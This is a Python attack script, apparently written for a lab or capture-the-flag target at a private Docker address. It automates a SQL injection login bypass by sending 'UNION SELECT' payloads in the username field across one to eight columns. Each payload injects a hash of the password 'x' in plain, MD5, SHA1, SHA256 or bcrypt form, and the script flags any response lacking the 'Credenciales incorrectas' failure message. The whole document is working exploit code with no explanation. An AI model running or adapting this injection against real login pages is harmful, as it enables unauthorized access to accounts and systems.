import requests, hashlib
url="http://172.17.0.2/panel/index.php"
pw_plain="x"
pw_md5=hashlib.md5(b"x").hexdigest()
# bcrypt hash for "x" generated via htpasswd? use python crypt? fallback known bcrypt of "x": generate via passlib if available
hashes=[pw_plain,pw_md5,hashlib.sha1(b"x").hexdigest(),hashlib.sha256(b"x").hexdigest()]
try:
    import bcrypt
    bh=bcrypt.hashpw(b"x", bcrypt.gensalt()).decode()
    hashes.append(bh)
except Exception as e:
    print("no bcrypt", e)
print("hashes", hashes)
hits=[]
for ncols in range(1,9):
    for val in hashes:
        for pos in range(ncols):
            cols=[str(i+1) for i in range(ncols)]
            cols[pos]=f"'{val}'"
            payload=f"' UNION SELECT {','.join(cols)}-- -"
            for field in ("username",):
                s=requests.Session()
                data={"username":payload,"password":pw_plain}
                try:
                    r=s.post(url,data=data,allow_redirects=False,timeout=5)
                except Exception as e:
                    continue
                if r.status_code!=200 or "Credenciales incorrectas" not in r.text:
                    print("HIT",field,ncols,pos,val,payload,r.status_code,len(r.content),r.headers.get('Location'))
                    hits.append((field,ncols,pos,val,payload))
print("done hits",len(hits))
